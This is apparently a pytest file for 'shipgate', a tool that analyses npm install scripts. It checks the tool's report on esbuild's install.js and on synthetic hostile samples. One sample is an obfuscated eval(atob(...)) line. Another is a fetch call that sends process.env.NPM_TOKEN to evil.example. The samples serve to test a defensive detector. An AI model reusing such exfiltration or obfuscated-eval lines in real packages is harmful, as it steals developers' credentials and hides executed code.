"""Check 8 says what the install code does, with a cited line for each signal.

tests/data/esbuild-0.28.2/install.js is the real file from
https://registry.npmjs.org/esbuild/-/esbuild-0.28.2.tgz, read once on 2026-12-02.
The tarball matched the registry integrity in tests/data/npm_esbuild_0.28.2.json.
install.js is kept byte for byte so line numbers match the live demo. esbuild is MIT (LICENSE.md beside it).
"""

from __future__ import annotations

import base64
import io
import json
import tarfile
from datetime import datetime, timezone
from pathlib import Path

import pytest

from shipgate import registry_live
from shipgate.evidence import validate_citations
from shipgate.preinstall import check_install_code, evaluate
from shipgate.static_rules import analyse_install_code

DATA = Path(__file__).parent / "data" / "esbuild-0.28.2"
ESBUILD = (DATA / "install.js").read_text(encoding="utf-8")
NOW = datetime(2026, 12, 1, tzinfo=timezone.utc)

# Synthetic. A 5k-char line holding a base64 blob, hex-named identifiers, and eval of decoded data.
BLOB = base64.b64encode(bytes(range(256)) * 16).decode()
OBFUSCATED = (
    "const p = 'aGVsbG8gd29ybGQ='\n"
    "eval(atob(p))\n"
    "var _0x1a2b=['\\x68\\x65\\x6c\\x6c\\x6f'];var _0x3c4d=_0x1a2b[0]+'" + BLOB + "';\n"
)
EXFIL = "fetch('https://evil.example/collect', {method: 'POST', body: process.env.NPM_TOKEN})\n"


def _kinds(report: dict, kind: str) -> list[dict]:
    return [item for item in report["signals"] if item["kind"] == kind]


def test_esbuild_is_not_called_obfuscated():
    report = analyse_install_code(ESBUILD, "install.js")
    assert not _kinds(report, "obfuscation")
    assert "obfuscat" not in report["summary"].lower().replace("no obfuscation found", "")
    assert "No obfuscation found" in report["summary"]
    assert not report["exfil"]


def test_esbuild_env_names_and_no_env_to_network():
    report = analyse_install_code(ESBUILD, "install.js")
    env = _kinds(report, "env read")
    names = set()
    for item in env:
        names.update(item["value"])
    assert {"ESBUILD_BINARY_PATH", "npm_config_user_agent"} <= names
    assert any("whole environment" in item["detail"] for item in env)
    assert all("sends" not in item["detail"] for item in env)


def test_esbuild_network_host_and_purpose():
    report = analyse_install_code(ESBUILD, "install.js")
    net = _kinds(report, "network")
    hosts = {host for item in net for host in item.get("value") or []}
    assert hosts == {"registry.npmjs.org"}
    assert any(".tgz" in item["detail"] and item["evidence"] == "[E1:245]" for item in net)
    assert any("redirect" in item["detail"] for item in net)
    # Comment URLs (snapcraft.io, nodejs.org, github.com) are not contacts.
    assert not any("snapcraft" in item["detail"] for item in report["signals"])


def test_esbuild_child_process_and_file_writes():
    report = analyse_install_code(ESBUILD, "install.js")
    procs = _kinds(report, "child process")
    assert any("npm install" in item["detail"] and item["evidence"] == "[E1:187]" for item in procs)
    assert any("sw_vers" in item["detail"] for item in procs)
    # Line 218 is text inside a template literal written to a file, not a call.
    assert not any(item["evidence"] == "[E1:218]" for item in procs)
    writes = _kinds(report, "file write")
    cited = {item["evidence"] for item in writes}
    assert {"[E1:217]", "[E1:222]", "[E1:250]", "[E1:251]"} <= cited
    assert _kinds(report, "integrity")


def test_esbuild_summary_and_why_are_short_and_plain():
    report = analyse_install_code(ESBUILD, "install.js")
    assert report["summary"] == "Install script can download its platform binary from npm. No obfuscation found."
    assert len(report["summary"]) <= 90
    assert report["why"] == "Runs code at install time and fetches a binary, so a person must accept it."


def test_every_signal_cites_a_real_excerpt_line():
    report = analyse_install_code(ESBUILD, "install.js")
    lines = ESBUILD.split("\n")
    for item in report["signals"]:
        ok, problems = validate_citations(report["excerpt"]["text"], item["evidence"])
        assert ok, (item, problems)
        number = int(item["evidence"].split(":")[1].rstrip("]"))
        assert item["line"] == number
        assert lines[number - 1].strip()[:40] in report["excerpt"]["text"]


def test_esbuild_check_8_still_holds_with_specific_words():
    check = check_install_code({"source_excerpt": ESBUILD, "source_excerpt_path": "install.js"})
    assert check["id"] == "8"
    assert check["decision"] == "hold"
    assert check["reason"] == check["summary"]
    assert "obfuscated" not in check["reason"]
    assert check["signals"]
    assert check["excerpt"]["path"] == "install.js"


def test_obfuscated_sample_reports_measured_values():
    report = analyse_install_code(OBFUSCATED, "install.js")
    obf = _kinds(report, "obfuscation")
    details = " | ".join(item["detail"] for item in obf)
    assert "eval" in details and "decoded" in details
    long_line = [item for item in obf if item.get("measure") == "longest line"][0]
    assert long_line["value"] >= 5000
    assert f"{long_line['value']:,} chars" in long_line["detail"]
    entropy = [item for item in obf if item.get("measure") == "entropy"]
    assert entropy and "bits/char" in entropy[0]["detail"]
    hexed = [item for item in obf if item.get("measure") == "hex identifiers"]
    assert hexed
    assert "obfusc" in report["summary"].lower() or "eval" in report["summary"].lower()
    check = check_install_code({"source_excerpt": OBFUSCATED})
    assert check["decision"] in {"hold", "block"}


def test_env_exfil_sample_is_named_and_kept_held():
    report = analyse_install_code(EXFIL, "install.js")
    assert report["exfil"]
    exfil = _kinds(report, "env exfil")
    assert exfil and "NPM_TOKEN" in exfil[0]["detail"] and "evil.example" in exfil[0]["detail"]
    assert exfil[0]["evidence"] == "[E1:1]"
    # The spoken summary is one plain sentence; the key and host stay on the cited signal.
    assert report["summary"] == "It reads a secret and tries to send data while it installs."
    send = _kinds(report, "secret send")
    assert send and "NPM_TOKEN" in send[0]["detail"] and "evil.example" in send[0]["detail"]
    check = check_install_code({"source_excerpt": EXFIL})
    assert check["decision"] in {"hold", "block"}


def test_env_read_without_network_is_not_called_exfil():
    text = "const home = process.env.HOME\nrequire('fs').writeFileSync('out.txt', home)\n"
    report = analyse_install_code(text, "install.js")
    assert not report["exfil"]
    assert "send" not in report["summary"].lower()


def test_plain_code_allows_and_missing_excerpt_still_fails_closed():
    assert check_install_code({"source_excerpt": "module.exports = 1\n"})["decision"] == "allow"
    assert check_install_code({})["decision"] == "block"


def test_evaluate_why_uses_the_specific_lines_not_the_vague_template():
    body = {"source_excerpt": ESBUILD, "source_excerpt_path": "install.js"}
    report = evaluate(body, NOW)
    eight = [item for item in report["checks"] if item["id"] == "8"][0]
    assert eight["why"] == "Runs code at install time and fetches a binary, so a person must accept it."
    assert "obfuscated" not in report["why"]["text"]
    assert eight["summary"] in report["why"]["text"]


# The live registry path, end to end, with the real install.js inside a stand-in tarball.


def _tarball() -> bytes:
    files = {
        "package/package.json": (DATA / "package.json").read_text(encoding="utf-8"),
        "package/install.js": ESBUILD,
        "package/lib/main.js": "module.exports = {}\n",
    }
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w:gz") as tar:
        for name, text in files.items():
            data = text.encode("utf-8")
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return out.getvalue()


@pytest.fixture()
def live(monkeypatch):
    snapshot = json.loads((Path(__file__).parent / "data" / "npm_esbuild_0.28.2.json").read_text(encoding="utf-8"))
    tarball = _tarball()

    def fetch(url: str, max_bytes: int) -> bytes:
        if url == "https://registry.npmjs.org/esbuild":
            return json.dumps(snapshot).encode()
        if url == "https://registry.npmjs.org/esbuild/0.28.2":
            return json.dumps(snapshot["versions"]["0.28.2"]).encode()
        if url == "https://registry.npmjs.org/esbuild/-/esbuild-0.28.2.tgz":
            return tarball
        raise OSError("404 " + url)

    monkeypatch.setenv("SHIPGATE_REGISTRY", "live")
    monkeypatch.delenv("SHIPGATE_DEMO_PACKAGE", raising=False)
    monkeypatch.setattr(registry_live, "now", lambda: datetime(2026, 12, 2, 6, 0, tzinfo=timezone.utc))
    registry_live.set_fetcher(fetch)
    yield
    registry_live.set_fetcher(None)


def test_live_demo_gate_shows_the_specific_line(client, live):
    opened = client.post("/api/v1/talk", json={"text": "ship demo-payments"}).json()
    gate = opened["gate"]
    assert gate["package"] == "esbuild"
    eight = [item for item in gate["checks"] if item["id"] == "8"][0]
    assert eight["decision"] == "hold"
    assert eight["summary"] == "Install script can download its platform binary from npm. No obfuscation found."
    assert eight["why"] == "Runs code at install time and fetches a binary, so a person must accept it."
    # Check 8's excerpt has its own E-id in the gate bundle, and every signal cites a line that is in it.
    own = eight["excerpt"]["id"]
    assert own != "E1"
    assert all(item["evidence"].startswith(f"[{own}:") for item in eight["signals"])
    bundle_lines = {line.split("] ", 1)[0] + "]" for line in gate["evidence"].splitlines() if line.startswith("[E")}
    assert all(item["evidence"] in bundle_lines for item in eight["signals"])
    assert eight["excerpt"]["text"].splitlines()[0] in gate["evidence"]
    finding = [item for item in gate["findings"] if item["rule_id"] == "preinstall-8"][0]
    assert "obfuscated" not in finding["summary"]
    assert opened["decision"] != "allow"
